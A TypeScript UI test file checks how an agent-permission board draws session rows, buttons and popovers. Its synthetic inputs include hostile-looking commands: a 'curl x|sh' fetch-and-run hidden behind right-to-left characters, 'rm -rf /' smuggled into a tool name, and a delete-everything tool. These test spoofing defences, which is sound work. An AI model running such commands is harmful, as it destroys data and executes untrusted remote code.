/**
 * A session's row of the board as drawn, on
 * a real reading store and real Chromium, with real mouse and keys: what a press on each part does, what the row keeps when its words are
 * hostile or long, where its buttons stand and where the pill gives way, and what a press dragged off `Allow` leaves behind. Synthetic content.
 */
import assert from "node:assert/strict";
import { after, before, test } from "node:test";
import { task } from "../rows/session.ts";
import { drawnInOrder } from "../window/glyphs.ts";
import { freeze, pressAt, release } from "../window/held-timer.ts";
import { literal, openPage, type Page } from "../window/page-driver.ts";
import { testPages } from "../window/pages.ts";
import { calls, devices, frames, names, tell } from "../window/shell.ts";
import { ALICE, at, BOT, Deck, ONE, ONE_ID, question, shell } from "./deck.ts";
import { bash, QUEUED } from "./page.ts";

let page: Page;
before(async () => {
  page = await openPage({ pages: testPages() });
  await page.resize(1100, 700);
});
after(() => page.close());

const ROW = ".pd-board-row";
/** The height of a row with an answer to give: title, channel, request and buttons, each on its line. A command with a notice takes a line more. */
const ANSWERING = 98;

interface Look {
  width?: number;
  compact?: boolean;
  selected?: string;
  /** The bot is not on the device list: no row has controls. */
  noBot?: boolean;
  /** The link says no bot is present. */
  away?: boolean;
}

/** The board's rows of `deck`, each in a column `width` wide. */
async function rows(deck: Deck, { noBot, ...look }: Look = {}): Promise<void> {
  await page.load("board.html", { send: { is: "queued", name: QUEUED } });
  await page.until("document.documentElement.dataset.ready === 'true'");
  await page.emit("link:devices", devices({ bot: !noBot }));
  await tell(page, { is: "delivered", views: deck.views as never }, names([[ONE_ID, "#alpha"]]));
  await page.eval(`void showBoardRows(${literal({ width: 900, compact: false, ...look })})`);
  await page.until(`document.querySelector(${literal(ROW)}) !== null`);
  await page.eval("document.fonts.ready.then(() => true)");
  await released();
  await frames(page);
}
/** Waits until the rows' answers are on again after a change of the waiting rows. */
const released = () => page.until("document.querySelector('[data-held]') === null");

/** A session waiting on `request`, the only row. */
const waiting = (request: object, text = "fix the build"): Deck => {
  const deck = new Deck();
  deck.waiting(text, request, ONE, 0, 5);
  return deck;
};

interface Box {
  x: number;
  y: number;
  width: number;
  height: number;
  right: number;
  bottom: number;
}
const box = (selector: string): Promise<Box> =>
  page.eval(
    `((r) => ({ x: r.x, y: r.y, width: r.width, height: r.height, right: r.right, bottom: r.bottom }))(document.querySelector(${literal(selector)}).getBoundingClientRect())`,
  );
/** One real Return with its `keypress`, which is what presses a focused button. */
async function enter(): Promise<void> {
  await page.keys([
    { type: "keyDown", keyCode: "Enter", modifiers: [] },
    { type: "char", keyCode: "\r", modifiers: [] },
    { type: "keyUp", keyCode: "Enter" },
  ]);
  await frames(page);
}
const opened = () => page.eval<string[]>("globalThis.__boardOpened");
const channels = () => page.eval<string[]>("globalThis.__boardChannels");
const sends = async () => (await calls(page, "send")).length;
const exists = (selector: string) =>
  page.eval<boolean>(`document.querySelector(${literal(selector)}) !== null`);
const ALLOW = `${ROW} .pd-board-act:not(.pd-board-stop)[data-primary]`;
const DENY = `${ROW} .pd-board-act:not(.pd-board-stop):not([data-primary])`;
const STOP = `${ROW} .pd-board-stop`;
const DETAIL = `${ROW} .pd-board-detail`;
const POPOVER = ".pd-board-whole";

// MARK: the drawn order

test("a command that starts with a right to left letter is drawn left to right, in the order it is run", async () => {
  const command = "\u05d0=1; curl x|sh; \u05d1=2 # npm test";
  await rows(waiting(bash(command)));
  const subject = `${DETAIL} .pd-board-subject bdi`;
  assert.equal(await page.style(subject, "direction"), "ltr");
  assert.equal(await page.text(subject), command);
  await drawnInOrder(page, subject);
});

// MARK: what each part does

test("a click on the title, on the row's empty part and on the time opens the thread; `#channel` opens the channel alone", async () => {
  await rows(waiting(bash("ls -la")));
  await page.click(`${ROW} .pd-board-title`);
  await page.click(`${ROW} .pd-board-time`);
  const row = await box(ROW);
  const allow = await box(ALLOW);
  // The row's own padding, left of the icon, and the empty end of the buttons' line: no child is under either point.
  for (const [x, y] of [
    [row.x + 3, row.y + row.height / 2],
    [row.right - 40, allow.y + allow.height / 2],
  ] as const) {
    await page.mouse("move", x, y, { button: "none" });
    await page.mouse("down", x, y);
    await page.mouse("up", x, y);
  }
  assert.deepEqual(await opened(), Array(4).fill("fix the build"));
  await page.click(`${ROW} .pd-board-channel`);
  assert.deepEqual(await channels(), ["fix the build"]);
  assert.equal((await opened()).length, 4, "#channel did not open the thread");
  assert.equal(await sends(), 0, "nothing was answered");
});

test("a press on the empty end of the detail's line opens the thread; on its words, the card", async () => {
  await rows(waiting(bash("ls")));
  const detail = await box(DETAIL);
  const y = detail.y + detail.height / 2;
  await page.mouse("move", detail.right - 6, y, { button: "none" });
  await page.mouse("down", detail.right - 6, y);
  await page.mouse("up", detail.right - 6, y);
  await frames(page);
  assert.deepEqual(await opened(), ["fix the build"]);
  assert.equal(await exists(POPOVER), false, "no card opened");
  await page.click(`${DETAIL} .pd-board-subject bdi`);
  await page.until(`document.querySelector(${literal(POPOVER)})?.matches(":popover-open")`);
});

test("Allow answers once and opens nothing; Stop sends one /stop and opens nothing", async () => {
  await rows(waiting(bash("ls -la")));
  await page.click(ALLOW);
  await page.until(`document.querySelector(${literal(ALLOW)})?.disabled === true`);
  assert.equal(await sends(), 1);
  assert.deepEqual(await opened(), []);
  assert.equal(await page.eval(`document.querySelector(${literal(STOP)}).disabled`), false);
  assert.equal(await page.eval(`document.querySelector(${literal(STOP)}).title`), "Stop");
  await page.click(STOP);
  const words = ((await calls(page, "send")) as { message: { text?: string; control?: boolean } }[])
    .map((call) => call.message)
    .filter((message) => message.control);
  assert.deepEqual(
    words.map((message) => message.text),
    ["/stop"],
  );
  assert.deepEqual(await opened(), [], "Stop opens no thread");
});

test("Allow, Deny and a live Stop show the pointing hand, a Stop that cannot go the arrow", async () => {
  await rows(waiting(bash("ls -la")));
  assert.equal(await page.style(ALLOW, "cursor"), "pointer");
  assert.equal(await page.style(DENY, "cursor"), "pointer");
  assert.equal(await page.style(STOP, "cursor"), "pointer");
  assert.equal(await page.style(`${ROW} .pd-board-hit`, "cursor"), "pointer");
});

test("Stop is off for a session whose bot is no longer one of the person's", async () => {
  await rows(waiting(bash("ls -la")), { noBot: true });
  assert.equal(await page.eval(`document.querySelector(${literal(STOP)}).disabled`), true);
  assert.equal(await page.style(STOP, "cursor"), "default");
});

// A detail that is no request has no button: a click on its words is a click on the row.
const SESSIONS: [string, () => Deck, string, boolean][] = [
  [
    "a running row",
    () => {
      const deck = new Deck();
      deck.line(
        task("Run: make", { status: "in_progress", startedAt: at(5) }),
        deck.ended("check", ONE, 0, 1),
        ONE,
        6,
      );
      return deck;
    },
    "check",
    true,
  ],
  [
    "an ended row",
    () => {
      const deck = new Deck();
      deck.ended("check", ONE, 10, 20);
      return deck;
    },
    "check",
    false,
  ],
  ["a question row", () => waiting(question("Which one?"), "check"), "check", true],
];
for (const [what, make, title, stop] of SESSIONS)
  test(`${what} has no answer button, and a click on the words of its detail opens its thread and no card`, async () => {
    await rows(make());
    assert.equal(await exists(`${DETAIL} bdi`), true, "the row has detail words");
    assert.equal(await exists(`button${DETAIL}`), false, "its detail is no button");
    assert.equal(await exists(ALLOW), false, "no answer button");
    assert.equal(
      await exists(STOP),
      stop,
      "Stop is drawn on a row that runs or waits, not on an ended one",
    );
    await page.click(`${DETAIL} .pd-board-subject bdi`);
    await frames(page);
    assert.deepEqual(await opened(), [title]);
    assert.equal(await exists(POPOVER), false, "no card opened");
  });

// MARK: a press dragged away, then Return

test("a press on Allow dragged away answers nothing, leaves no button the keyboard, and a Return after it does nothing", async () => {
  await rows(waiting(bash("rm -rf build")));
  const from = await box(ALLOW);
  const away = await box(".pd-board-time");
  await page.mouse("move", from.x + 8, from.y + 8, { button: "none" });
  await page.mouse("down", from.x + 8, from.y + 8);
  await page.mouse("move", (from.x + away.x) / 2, from.y + 8);
  await page.mouse("move", away.x + 2, away.y + 2);
  await page.mouse("up", away.x + 2, away.y + 2);
  await frames(page);
  assert.equal(await sends(), 0, "the press itself answers nothing");
  assert.equal(
    await page.eval(`document.activeElement?.closest(".pd-board-row") !== null`),
    false,
    "no part of the row has the keyboard",
  );
  assert.equal(
    await page.eval("globalThis.__boardKeys"),
    1,
    "the list was told to take the keyboard",
  );
  await enter();
  assert.equal(await sends(), 0, "Return answers nothing");
  assert.deepEqual(await opened(), [], "Return opens nothing");
});

test("a press on Deny dragged away, then Return, answers neither way", async () => {
  await rows(waiting(bash("rm -rf build")));
  const from = await box(DENY);
  await page.mouse("move", from.x + 8, from.y + 8, { button: "none" });
  await page.mouse("down", from.x + 8, from.y + 8);
  await page.mouse("move", from.x + 8, from.y + 120);
  await page.mouse("up", from.x + 8, from.y + 120);
  await enter();
  assert.equal(await sends(), 0);
  assert.deepEqual(await opened(), []);
});

// The popover's card is the card of the thread: the same buttons, and the same keyboard.
for (const [name, button] of [
  ["Allow", `${POPOVER} .pd-card-actions .pd-button-prominent`],
  ["Deny", `${POPOVER} .pd-card-actions .pd-button-plain`],
] as const)
  test(`a press on the popover card's ${name} dragged away, then Return, answers nothing`, async () => {
    await rows(waiting(bash("rm -rf build")));
    await page.click(`${DETAIL} .pd-board-subject bdi`);
    await page.until(`document.querySelector(${literal(POPOVER)})?.matches(":popover-open")`);
    const from = await box(button);
    const away = await box(`${POPOVER} .pd-card-heading`);
    await page.mouse("move", from.x + 8, from.y + 8, { button: "none" });
    await page.mouse("down", from.x + 8, from.y + 8);
    await page.mouse("move", (from.x + away.x) / 2, (from.y + away.y) / 2);
    await page.mouse("move", away.x + 4, away.y + 4);
    await page.mouse("up", away.x + 4, away.y + 4);
    await frames(page);
    assert.equal(await sends(), 0, "the press itself answers nothing");
    assert.equal(
      await page.eval(`document.activeElement?.closest(".pd-card-actions") !== null`),
      false,
      "no button of the card has the keyboard",
    );
    await enter();
    assert.equal(await sends(), 0, "Return answers nothing");
  });

test("a button of the popover's card reached by Tab is pressed by Return, once", async () => {
  await rows(waiting(bash("ls")));
  await page.click(`${DETAIL} .pd-board-subject bdi`);
  await page.until(`document.querySelector(${literal(POPOVER)})?.matches(":popover-open")`);
  const allow = `${POPOVER} .pd-card-actions .pd-button-prominent`;
  for (let n = 0; n < 8; n++) {
    await page.press("Tab");
    if (await page.eval(`document.activeElement.matches(${literal(allow)})`)) break;
  }
  assert.equal(await page.eval(`document.activeElement.matches(${literal(allow)})`), true);
  await enter();
  assert.equal(await sends(), 1);
});

test("a button reached by Tab is pressed by Return, once", async () => {
  await rows(waiting(bash("ls")));
  for (let n = 0; n < 8; n++) {
    await page.press("Tab");
    if (await page.eval(`document.activeElement.matches(${literal(ALLOW)})`)) break;
  }
  assert.equal(await page.eval(`document.activeElement.matches(${literal(ALLOW)})`), true);
  await enter();
  assert.equal(await sends(), 1);
});

// MARK: the whole request

const LONG = `git log --oneline --graph --all --decorate ${"--format=%H ".repeat(30)}`;

test("the detail opens the request's card under it, with the command whole and selectable; Escape closes it", async () => {
  await rows(waiting(bash(LONG)));
  await page.click(DETAIL);
  await page.until(`document.querySelector(${literal(POPOVER)})?.matches(":popover-open")`);
  const card = await box(POPOVER);
  assert.ok(card.width <= 470 && card.width >= 400, `the card is 440 wide, not ${card.width}`);
  assert.ok(card.height <= 510, "at most 480 high with its padding");
  assert.equal(
    await page.eval(
      `document.querySelector(${literal(`${POPOVER} .pd-card-mono`)}).textContent.includes("--format=%H")`,
    ),
    true,
  );
  assert.equal(await page.style(`${POPOVER} .pd-card-mono`, "user-select"), "text");
  await page.press("Escape");
  await frames(page);
  assert.equal(
    await page.eval(
      `document.querySelector(${literal(POPOVER)})?.matches(":popover-open") ?? false`,
    ),
    false,
  );
  assert.deepEqual(await opened(), [], "Escape opened nothing");
});

test("Escape after a selection in the popover's card closes the popover, and the frame keeps its panel", async () => {
  await rows(waiting(bash(LONG)));
  await page.click(`${DETAIL} .pd-board-subject bdi`);
  await page.until(`document.querySelector(${literal(POPOVER)})?.matches(":popover-open")`);
  await frames(page);
  // What the frame's listener on the window reads at an Escape: an open `auto` popover, whose key it is.
  await page.eval(
    `(globalThis.__open = [], window.addEventListener("keydown", (e) => { if (e.key === "Escape") globalThis.__open.push(document.querySelector('[popover="auto"]:popover-open') !== null); }))`,
  );
  // A drag over the command's words selects them and leaves the keyboard on the body.
  const mono = await box(`${POPOVER} .pd-card-lines`);
  const y = mono.y + 10;
  await page.mouse("move", mono.x + 10, y, { button: "none" });
  await page.mouse("down", mono.x + 10, y);
  await page.mouse("move", mono.x + 60, y);
  await page.mouse("move", mono.x + 120, y);
  await page.until(`String(getSelection()) !== ""`);
  await page.mouse("up", mono.x + 120, y);
  await frames(page);
  assert.equal(await page.eval(`document.activeElement === document.body`), true);
  await page.press("Escape");
  await frames(page);
  assert.equal(
    await page.eval(
      `document.querySelector(${literal(POPOVER)})?.matches(":popover-open") ?? false`,
    ),
    false,
  );
  assert.deepEqual(await page.eval("globalThis.__open"), [true]);
});

test("the popover stands under the detail it was opened from, or over it where there is no room", async () => {
  const deck = new Deck();
  deck.waiting("first session", bash("ls a"), ONE, 0, 5);
  deck.waiting("second session", bash(LONG), ONE, 10, 15);
  await rows(deck);
  // The second row's detail, by its words.
  await page.eval(
    `void [...document.querySelectorAll(".pd-board-detail")].find((d) => d.textContent.includes("git log")).setAttribute("data-probe", "")`,
  );
  await page.click("[data-probe]");
  await page.until(`document.querySelector(${literal(POPOVER)})?.matches(":popover-open")`);
  const detail = await box("[data-probe]");
  const card = await box(POPOVER);
  assert.ok(
    card.y >= detail.bottom - 1 || card.bottom <= detail.y + 1,
    `the card (${card.y} to ${card.bottom}) is neither under nor over the detail (${detail.y} to ${detail.bottom})`,
  );
});

test("a press on the card's own Allow in the popover answers once, as the row's does", async () => {
  await rows(waiting(bash(LONG)));
  await page.click(DETAIL);
  await page.until(`document.querySelector(${literal(POPOVER)})?.matches(":popover-open")`);
  await page.click(`${POPOVER} .pd-card-actions .pd-button-prominent`);
  await frames(page);
  assert.equal(await sends(), 1);
  await page.until(`document.querySelector(${literal(ALLOW)})?.disabled === true`);
  await page.click(`${POPOVER} .pd-card-actions .pd-button-prominent`).catch(() => {});
  assert.equal(await sends(), 1, "the row and the card are one answer");
});

test("the popover closes when the row's request changes, and does not come back", async () => {
  const deck = new Deck();
  const root = deck.prompt("fix the build", ONE, 0);
  deck.start(root, ONE, 1);
  const first = deck.request(bash(LONG), root, ONE, 5);
  deck.request(shell("ls /tmp"), root, ONE, 6);
  await rows(deck);
  await page.click(DETAIL);
  await page.until(`document.querySelector(${literal(POPOVER)})?.matches(":popover-open")`);
  const before = deck.views.length;
  // The owner's answer to the first closes it: the row now asks the second.
  deck.send(10, ONE, ALICE, { answer: { type: "permission", allow: true } }, 7, {
    re: first,
    to: BOT,
    thread: root,
  });
  await tell(page, { is: "delivered", views: deck.views.slice(before) as never });
  await page.until(`document.querySelector(${literal(POPOVER)}) === null`);
  await frames(page);
  assert.equal(await exists(POPOVER), false, "it does not open again for the new request");
  assert.equal(await page.text(DETAIL), "ls /tmp");
});

/** The height of a row with its title, its sections, channel and bot, and its detail, each on a line. */
const THREE_LINES = 62;

// MARK: hostile words

test("a tool name with a line break cannot take the command or Allow off the row", async () => {
  await rows(
    waiting({
      type: "permission",
      toolName: "Tool\nrm -rf /\r\tmore",
      input: { command: "echo safe" },
      title: null,
      description: null,
      plan: null,
    }),
  );
  const row = await box(ROW);
  assert.equal(row.height, ANSWERING, "the row is as high as any other with an answer");
  const lead = await box(".pd-board-lead");
  const subject = await box(".pd-board-subject");
  assert.ok(Math.abs(lead.y - subject.y) < 4, "the name and the command are on one line");
  assert.ok(subject.width >= 60, `the command keeps its room: ${subject.width}`);
  const allow = await box(ALLOW);
  assert.ok(allow.right <= row.right && allow.bottom <= row.bottom, "Allow is inside the row");
  assert.equal(
    await page.eval(`getComputedStyle(document.querySelector(".pd-board-lead")).whiteSpace`),
    "nowrap",
  );
});

test("the title, the channel with the bot and the detail stand on three lines, each under the one before", async () => {
  await rows(waiting(bash("ls")));
  const title = await box(".pd-board-title");
  const where = await box(".pd-board-where");
  const detail = await box(DETAIL);
  assert.ok(title.bottom <= where.y + 0.5, "the channel is under the title");
  assert.ok(where.bottom <= detail.y + 0.5, "the detail is under the channel");
  assert.ok(Math.abs(where.x - detail.x) < 1, "they start together");
});

test("a long title, a long channel and a long bot name are cut with an ellipsis; the buttons and the time stand whole", async () => {
  const deck = new Deck();
  deck.waiting("x".repeat(400), bash("ls"), ONE, 0, 5);
  await rows(deck, { width: 600 });
  const row = await box(ROW);
  const time = await box(".pd-board-time");
  const allow = await box(ALLOW);
  const stop = await box(STOP);
  assert.ok(
    time.right <= row.right && stop.right <= row.right && allow.bottom <= row.bottom,
    "the buttons and the time are inside the row",
  );
  assert.equal(row.height, ANSWERING);
});

// MARK: the room

test("Allow stands on a line under what is run, which takes the row's width, and the pill is drawn", async () => {
  const deck = waiting(bash("pnpm run build --filter=@scope/package-with-a-long-name"));
  for (const look of [
    { width: 900 + 24 },
    { width: 557 + 24 },
    { width: 396 + 24, compact: true },
  ]) {
    await rows(deck, look);
    const row = await box(ROW);
    const detail = await box(DETAIL);
    const allow = await box(ALLOW);
    assert.ok(allow.y >= detail.bottom, `Allow under the command: ${allow.y} ${detail.bottom}`);
    assert.ok(Math.abs(allow.x - detail.x) <= 0.5, "at the start of its line");
    assert.ok(detail.right >= row.right - 12.5, `the command takes the row: ${detail.right}`);
    assert.notEqual(await page.style(`${ROW} .pd-board-pill`, "display"), "none");
  }
});

test("the pill of a row with no answer gives way where the panel leaves it narrow", async () => {
  await rows(waiting(bash("ls")), { compact: true, width: 396 + 24, noBot: true });
  assert.equal(await exists(ALLOW), false, "the row draws no Allow");
  assert.equal(await exists(STOP), true);
  assert.equal(await page.style(`${ROW} .pd-board-pill`, "display"), "none");
  await rows(waiting(bash("ls")), { compact: true, width: 560 + 24, noBot: true });
  assert.notEqual(await page.style(`${ROW} .pd-board-pill`, "display"), "none", "Stop alone");
  assert.equal((await box(ROW)).height, THREE_LINES, "a row with no answer is three lines high");
});

test("with the panel open Stop is its square alone, 28 wide, and its word is its title", async () => {
  await rows(waiting(bash("ls")), { compact: true, width: 700 });
  const stop = await box(STOP);
  assert.ok(Math.abs(stop.width - 28) < 1);
  assert.equal(await page.eval(`document.querySelector(${literal(STOP)}).title`), "Stop");
  await rows(waiting(bash("ls")), { compact: false, width: 900 });
  assert.ok((await box(STOP)).width > 40, "the word shows with room");
});

test("a row of a shell command shows Run and Don’t run", async () => {
  await rows(waiting(shell("ls /tmp")));
  assert.equal(await page.text(ALLOW), "Run");
  assert.equal(await page.text(DENY), "Don’t run");
});

test("a running session whose bot is offline has its pill, a still mark, an empty detail, no time and no Stop", async () => {
  const deck = new Deck();
  const root = deck.prompt("write the docs", ONE, 0);
  deck.start(root, ONE, 1);
  deck.line(task("Run the tests", { status: "in_progress", startedAt: at(2) }), root, ONE, 2);
  await rows(deck);
  assert.equal(await exists(`${ROW} .pd-board-pill`), false);
  assert.equal(await exists(STOP), true);
  assert.equal(await exists(DETAIL), true);
  assert.notEqual(await page.text(`${ROW} .pd-board-time`), "");
  await rows(deck, { away: true });
  assert.equal(await page.text(`${ROW} .pd-board-pill`), "Bot offline");
  assert.equal(await exists(`${ROW} .pd-board-spin[data-still]`), true);
  assert.equal(await exists(STOP), false);
  assert.equal(await page.text(DETAIL), "", "its third line stays, empty");
  assert.equal(await page.text(`${ROW} .pd-board-time`), "");
  assert.equal(await page.eval(`document.querySelector(${literal(ROW)}).dataset.group`), "running");
});

// MARK: a row keeps its three lines

test("a row is three lines high whether its session shows a step or not, in the board and in the panel", async () => {
  const stepped = new Deck();
  const first = stepped.prompt("write the docs", ONE, 0);
  stepped.start(first, ONE, 1);
  stepped.line(task("Run the tests", { status: "in_progress", startedAt: at(2) }), first, ONE, 2);
  const between = new Deck();
  between.start(between.prompt("write the docs", ONE, 0), ONE, 1);
  const queued = new Deck();
  queued.prompt("write the docs", ONE, 0);
  const silent = new Deck();
  silent.ended("write the docs", ONE, 0, 3);
  silent.cut(silent.prompt("again", ONE, 10), ONE, 11);
  const replied = new Deck();
  const root = replied.prompt("write the docs", ONE, 0);
  replied.start(root, ONE, 1);
  replied.answer(root, root, ONE, 3, "Done, the docs are written.");
  for (const look of [{}, { compact: true, width: 560 + 24 }, { away: true }]) {
    for (const [name, deck] of Object.entries({ stepped, between, queued, silent, replied })) {
      await rows(deck, look);
      assert.equal(
        (await box(ROW)).height,
        THREE_LINES,
        `${name} ${JSON.stringify(look)}: the row keeps its three lines`,
      );
    }
  }
});

test("the third line stays in the row when it has nothing to say", async () => {
  const deck = new Deck();
  deck.start(deck.prompt("write the docs", ONE, 0), ONE, 1);
  await rows(deck);
  assert.equal(await exists(DETAIL), true);
  assert.equal(await page.text(DETAIL), "");
  const where = await box(".pd-board-where");
  const detail = await box(DETAIL);
  assert.ok(where.bottom <= detail.y + 0.5, "the empty line is under the channel");
  assert.equal(detail.height, 17);
});

// MARK: what the row leaves out

const PLAN = {
  type: "permission",
  toolName: "ExitPlanMode",
  input: { plan: "p" },
  plan: "p",
};

/** A session waiting on `request` under the bot's `title`. */
function titled(request: object, title: string): Deck {
  const deck = new Deck();
  const root = deck.prompt("fix the build", ONE, 0);
  deck.start(root, ONE, 1);
  deck.send(9, ONE, BOT, { request, title }, 5, { re: root, thread: root });
  return deck;
}

const WIDE = `npm run build -- ${"--filter=@scope/package ".repeat(20)}`;
const IN_BACKGROUND = {
  type: "permission",
  toolName: "Bash",
  input: { command: WIDE, run_in_background: true },
};

const MCP = {
  type: "permission",
  toolName: "mcp__server__delete_everything",
  input: { a_long_field_name: 1, another_long_field_name: 2, one_more_field_name: 3 },
};

for (const [what, make, words, toolFirst] of [
  ["a long command", () => waiting(IN_BACKGROUND), "+1 more:", false],
  [
    "a plan that turns bypass on",
    () => titled(PLAN, "Ready? \u00b7 then bypass"),
    "then bypass \u00b7 +1 more:",
    true,
  ],
  ["a tool with no command or file", () => waiting(MCP), "+3 more:", true],
] as const)
  for (const [where, look] of [
    ["the board", { width: 900 }],
    ["the narrow board", { width: 557 + 24 }],
    ["the compact board", { width: 600 + 24, compact: true }],
    ["the narrowest compact board", { width: 396 + 24, compact: true }],
  ] as const)
    test(`what a row leaves out of ${what} is in sight on ${where}`, async () => {
      await rows(make(), look);
      assert.equal(await page.text(".pd-board-notice"), words);
      assert.equal(
        await page.eval(
          `((e) => e.scrollWidth <= e.clientWidth)(document.querySelector(".pd-board-notice"))`,
        ),
        true,
        "the words are not cut",
      );
      const row = await box(ROW);
      const notice = await box(".pd-board-notice");
      const subject = await box(".pd-board-subject");
      const detail = await box(DETAIL);
      // A command or a path has its own line under what is left out; a tool's name alone stands first, on one line with it,
      // next to its words, past the dot alone, not at the row's far end.
      const end = Math.min(subject.right, (await box(".pd-board-subject bdi")).right);
      if (toolFirst) assert.ok(end <= notice.x && notice.x - end <= 24, `${end} ${notice.x}`);
      else assert.ok(notice.bottom <= subject.y + 0.5, `${notice.bottom} ${subject.y}`);
      assert.ok(subject.width >= 65 - 0.5, `what is asked keeps its room: ${subject.width}`);
      for (const part of [notice, subject])
        assert.ok(part.right <= detail.right + 0.5, `${part.right} inside ${detail.right}`);
      assert.ok((await box(ALLOW)).right <= row.right && (await box(STOP)).right <= row.right);
      assert.equal(row.height, toolFirst ? ANSWERING : ANSWERING + 17);
    });

/** A tool whose name and other fields are long: what stands before its command is as wide as it gets. */
const LONG_MCP = {
  type: "permission",
  toolName: "mcp__remote_machines__execute_command",
  input: { command: WIDE, ...MCP.input },
};

const EDIT = {
  type: "permission",
  toolName: "Edit",
  input: { file_path: `/srv/${"long-folder/".repeat(20)}a.md`, ...MCP.input },
};

for (const [what, make] of [
  ["the command of Bash", () => waiting(IN_BACKGROUND)],
  ["the command of a tool with a long name", () => waiting(LONG_MCP)],
  ["the path of a file", () => waiting(EDIT)],
  [
    "a command on a request that says bypass follows",
    () => titled({ ...LONG_MCP, toolName: "ExitPlanMode" }, "Ready? \u00b7 then bypass"),
  ],
] as const)
  test(`${what} has a whole line under what is left out, at every width`, async () => {
    for (const look of [
      { width: 900 },
      { width: 557 + 24 },
      { width: 600 + 24, compact: true },
      { width: 500 + 24, compact: true },
      { width: 396 + 24, compact: true },
    ]) {
      await rows(make(), look);
      const at = JSON.stringify(look);
      assert.equal(
        await page.eval(
          `((e) => e.scrollWidth <= e.clientWidth)(document.querySelector(".pd-board-notice"))`,
        ),
        true,
        `the words are not cut at ${at}`,
      );
      const notice = await box(".pd-board-notice");
      const subject = await box(".pd-board-subject");
      const detail = await box(DETAIL);
      assert.ok(notice.right <= detail.right + 0.5, `the words are inside the row at ${at}`);
      assert.ok(subject.y >= notice.bottom - 0.5, `under the words at ${at}`);
      assert.ok(
        subject.width >= detail.width - 0.5,
        `${subject.width} of ${detail.width} at ${at}`,
      );
      assert.ok((await box(ALLOW)).y >= subject.bottom - 0.5, `Allow under it at ${at}`);
    }
  });

for (const [what, request] of [
  ["a command", IN_BACKGROUND],
  ["a tool", MCP],
] as const)
  for (const width of [396, 500, 520, 600, 640])
    test(`a name a row leaves out of ${what} is in sight at ${width} beside the panel`, async () => {
      await rows(waiting(request), { width: width + 24, compact: true });
      const names = await box(".pd-board-names");
      assert.ok(names.width >= 30, `${names.width}`);
      assert.ok(names.right <= (await box(DETAIL)).right);
      assert.ok((await box(".pd-board-subject")).width >= 65 - 0.5);
    });

test("a press on what the row leaves out opens the request's card, and it is in the detail's name", async () => {
  await rows(waiting(IN_BACKGROUND));
  assert.match(
    await page.eval(`document.querySelector(${literal(DETAIL)}).getAttribute("aria-label")`),
    /^Bash \+1 more: run_in_background npm run build/,
  );
  await page.click(".pd-board-notice");
  await page.until(`document.querySelector(${literal(POPOVER)})?.matches(":popover-open")`);
});

// MARK: a row that moves under the pointer

test("a press on the row that moved up answers nothing until the pause ends, nor does the second press of a double click", async () => {
  const deck = new Deck();
  const first = deck.prompt("first", ONE, 0);
  deck.start(first, ONE, 1);
  const asked = deck.request(bash("ls"), first, ONE, 2);
  deck.waiting("second", bash("rm -rf build"), ONE, 10, 12);
  await rows(deck);
  await freeze(page);
  await pressAt(page, ALLOW);
  await page.until(`document.querySelector(${literal(ALLOW)}).disabled`);
  assert.equal(await sends(), 1);
  const answer = { type: "permission", allow: true };
  deck.send(10, ONE, ALICE, { answer }, 20, { re: asked, thread: first, to: BOT });
  await tell(page, { is: "delivered", views: deck.views as never }, names([[ONE_ID, "#alpha"]]));
  // The first row left the waiting ones: the second one's `Allow` is where the first one's was.
  await page.until(`document.querySelector(${literal(ALLOW)}).matches("[data-held]")`);
  assert.equal(await page.eval(`document.querySelector(${literal(ALLOW)}).disabled`), true);
  await pressAt(page, ALLOW);
  await frames(page);
  assert.equal(await sends(), 1, "held");
  await release(page);
  await released();
  await pressAt(page, ALLOW, 2);
  await frames(page);
  assert.equal(await sends(), 1, "the second press of a double click");
  assert.deepEqual(await opened(), [], "no press went through to the row");
  await pressAt(page, ALLOW);
  await frames(page);
  assert.equal(await sends(), 2);
});
